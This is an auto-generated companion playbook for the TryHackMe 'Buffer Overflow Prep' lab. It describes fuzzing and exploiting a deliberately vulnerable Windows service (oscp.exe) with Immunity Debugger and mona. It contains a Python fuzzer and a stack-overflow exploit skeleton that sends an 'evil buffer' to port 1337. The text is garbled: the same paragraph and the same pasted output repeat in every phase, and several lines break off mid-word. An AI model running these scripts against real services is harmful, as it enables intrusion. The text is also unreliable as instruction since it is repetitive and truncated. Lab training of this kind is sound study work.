# Buffer Overflow Prep

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8DD6461BC9CB409E`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Buffer Overflow Prep.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Buffer%20Overflow%20Prep.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

This room uses a 32-bit Windows 7 VM with Immunity Debugger and Putty preinstalled. Windows Firewall and Defender have both been disabled to make exploit writing easier. You can log onto the machine using RDP with the following credentials: admin/password I suggest using the xfreerdp command: xfreerdp /u:admin /p:password /cert:ignore /v:MACHINE_IP /workarea If Windows prompts you to choose a location for your network, choose the "Home" option. On your Desktop there should be a folder called "vulnerable-apps". Inside this folder are a number of binaries which are vulnerable to simple stack based buffer overflows (the type taught on the PWK/OSCP course): The SLMail installer. The brainpan bin

## Concept

This room uses a 32-bit Windows 7 VM with Immunity Debugger and Putty preinstalled. Windows Firewall and Defender have both been disabled to make exploit writing easier. You can log onto the machine using RDP with the following credentials: admin/password I suggest using the xfreerdp command: xfreerdp /u:admin /p:password /cert:ignore /v:MACHINE_IP /workarea If Windows prompts you to choose a location for your network, choose the "Home" option. On your Desktop there should be a folder called "vulnerable-apps". Inside this folder are a number of binaries which are vulnerable to simple stack based buffer overflows (the type taught on the PWK/OSCP course): The SLMail installer. The brainpan bin

## Objective

Reproduce the documented solution for Buffer Overflow Prep and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Deploy VM
- oscp.exe - OVERFLOW1
- oscp.exe - OVERFLOW1 (command 2)
- oscp.exe - OVERFLOW1 (command 3)

## Tools

nmap, netcat, python, strings, file

## Phases

### analysis: Deploy VM

This room uses a 32-bit Windows 7 VM with Immunity Debugger and Putty preinstalled. Windows Firewall and Defender have both been disabled to make exploit writing easier. You can log onto the machine using RDP with the following credentials: admin/password I suggest using the xfreerdp command: xfreerdp /u:admin /p:password /cert:ignore /v:MACHINE_IP /workarea If Windows prompts you to choose a location for your network, choose the "Home" option. On your Desktop there should be a folder called "vu

**Expected:** ┌──(kali㉿kali)-[~]
└─$ xfreerdp /u:'admin' /p:'password' /v:{target_ip} /size:85%

### analysis: oscp.exe - OVERFLOW1

Right-click the Immunity Debugger icon on the Desktop and choose "Run as administrator". When Immunity loads, click the open file icon, or choose File -> Open. Navigate to the vulnerable-apps folder on the admin user's desktop, and then the "oscp" folder. Select the "oscp" (oscp.exe) binary and click "Open". The binary will open in a "paused" state, so click the red play icon or choose Debug -> Run. In a terminal window, the oscp.exe binary should be running, and tells us that it is listening on

```bash
nc {target_ip} 1337
```

**Expected:** !mona config -set workingfolder c:\mona\%p
...
!mona findmsp -distance 600
...
EIP contains normal pattern : ... (offset XXXX)
...
!mona bytearray -b "\x00"
...
!mona jmp -r esp -cpb "\x00"
...
┌──(kali㉿kali)-[~]
└─$ nc {target_ip} 1337         
Welcome to OSCP Vulnerable Server! Enter HELP for help.
HELP
Valid Commands:
HELP
OVERFLOW1 [value]
OVERFLOW2 [value]
OVERFLOW3 [value]
OVERFLOW4 [value]
OVERFLOW5 [value]
OVERFLOW6 [value]
OVERFLOW7 [value]
OVERFLOW8 [value]
OVERFLOW9 [value]
OVERFLOW10 [value]
EXIT
OVERFLOW1 test
OVERFLOW1 COMPLETE

┌──(kali㉿kali)-[~]
└─$ mkdir bufferoverflow
                                                                                                                 
┌──(kali㉿kali)-[~]
└─$ cd bufferoverflow      
                                                                                                                 
┌──(kali㉿kali)-[~/bufferoverflow]
└─$ nano fuzzer.py      
                                                                                                                 
┌──(kali㉿kali)-[~/bufferoverflow]
└─$ python3 fuzzer.py 
Fuzzing with 100 bytes
Fuzzing with 200 bytes
Fuzzing with 300 bytes
Fuzzing with 400 bytes
Fuz
...
L

### analysis: oscp.exe - OVERFLOW1 (command 2)

Right-click the Immunity Debugger icon on the Desktop and choose "Run as administrator". When Immunity loads, click the open file icon, or choose File -> Open. Navigate to the vulnerable-apps folder on the admin user's desktop, and then the "oscp" folder. Select the "oscp" (oscp.exe) binary and click "Open". The binary will open in a "paused" state, so click the red play icon or choose Debug -> Run. In a terminal window, the oscp.exe binary should be running, and tells us that it is listening on

```text
#!/usr/bin/env python3

import socket, time, sys

ip = "{target_ip}"

port = 1337
timeout = 5
prefix = "OVERFLOW1 "

string = prefix + "A" * 100

while True:
  try:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
      s.settimeout(timeout)
      s.connect((ip, port))
      s.recv(1024)
      print("Fuzzing with {} bytes".format(len(string) - len(prefix)))
      s.send(bytes(string, "latin-1"))
      s.recv(1024)
  except:
    print("Fuzzing crashed at {} bytes".format(len(string) - len(prefix)))
    sys.exit(0)
  string += 100 * "A"
  time.sleep(1)
```

**Expected:** !mona config -set workingfolder c:\mona\%p
...
!mona findmsp -distance 600
...
EIP contains normal pattern : ... (offset XXXX)
...
!mona bytearray -b "\x00"
...
!mona jmp -r esp -cpb "\x00"
...
┌──(kali㉿kali)-[~]
└─$ nc {target_ip} 1337         
Welcome to OSCP Vulnerable Server! Enter HELP for help.
HELP
Valid Commands:
HELP
OVERFLOW1 [value]
OVERFLOW2 [value]
OVERFLOW3 [value]
OVERFLOW4 [value]
OVERFLOW5 [value]
OVERFLOW6 [value]
OVERFLOW7 [value]
OVERFLOW8 [value]
OVERFLOW9 [value]
OVERFLOW10 [value]
EXIT
OVERFLOW1 test
OVERFLOW1 COMPLETE

┌──(kali㉿kali)-[~]
└─$ mkdir bufferoverflow
                                                                                                                 
┌──(kali㉿kali)-[~]
└─$ cd bufferoverflow      
                                                                                                                 
┌──(kali㉿kali)-[~/bufferoverflow]
└─$ nano fuzzer.py      
                                                                                                                 
┌──(kali㉿kali)-[~/bufferoverflow]
└─$ python3 fuzzer.py 
Fuzzing with 100 bytes
Fuzzing with 200 bytes
Fuzzing with 300 bytes
Fuzzing with 400 bytes
Fuz
...
L

### analysis: oscp.exe - OVERFLOW1 (command 3)

Right-click the Immunity Debugger icon on the Desktop and choose "Run as administrator". When Immunity loads, click the open file icon, or choose File -> Open. Navigate to the vulnerable-apps folder on the admin user's desktop, and then the "oscp" folder. Select the "oscp" (oscp.exe) binary and click "Open". The binary will open in a "paused" state, so click the red play icon or choose Debug -> Run. In a terminal window, the oscp.exe binary should be running, and tells us that it is listening on

```text
import socket

ip = "{target_ip}"
port = 1337

prefix = "OVERFLOW1 "
offset = 0
overflow = "A" * offset
retn = ""
padding = ""
payload = ""
postfix = ""

buffer = prefix + overflow + retn + padding + payload + postfix

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

try:
  s.connect((ip, port))
  print("Sending evil buffer...")
  s.send(bytes(buffer + "\r\n", "latin-1"))
  print("Done!")
except:
  print("Could not connect.")
```

**Expected:** !mona config -set workingfolder c:\mona\%p
...
!mona findmsp -distance 600
...
EIP contains normal pattern : ... (offset XXXX)
...
!mona bytearray -b "\x00"
...
!mona jmp -r esp -cpb "\x00"
...
┌──(kali㉿kali)-[~]
└─$ nc {target_ip} 1337         
Welcome to OSCP Vulnerable Server! Enter HELP for help.
HELP
Valid Commands:
HELP
OVERFLOW1 [value]
OVERFLOW2 [value]
OVERFLOW3 [value]
OVERFLOW4 [value]
OVERFLOW5 [value]
OVERFLOW6 [value]
OVERFLOW7 [value]
OVERFLOW8 [value]
OVERFLOW9 [value]
OVERFLOW10 [value]
EXIT
OVERFLOW1 test
OVERFLOW1 COMPLETE

┌──(kali㉿kali)-[~]
└─$ mkdir bufferoverflow
                                                                                                                 
┌──(kali㉿kali)-[~]
└─$ cd bufferoverflow      
                                                                                                                 
┌──(kali㉿kali)-[~/bufferoverflow]
└─$ nano fuzzer.py      
                                                                                                                 
┌──(kali㉿kali)-[~/bufferoverflow]
└─$ python3 fuzzer.py 
Fuzzing with 100 bytes
Fuzzing with 200 bytes
Fuzzing with 300 bytes
Fuzzing with 400 bytes
Fuz
...
L

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Buffer Overflow Prep.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Buffer%20Overflow%20Prep.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
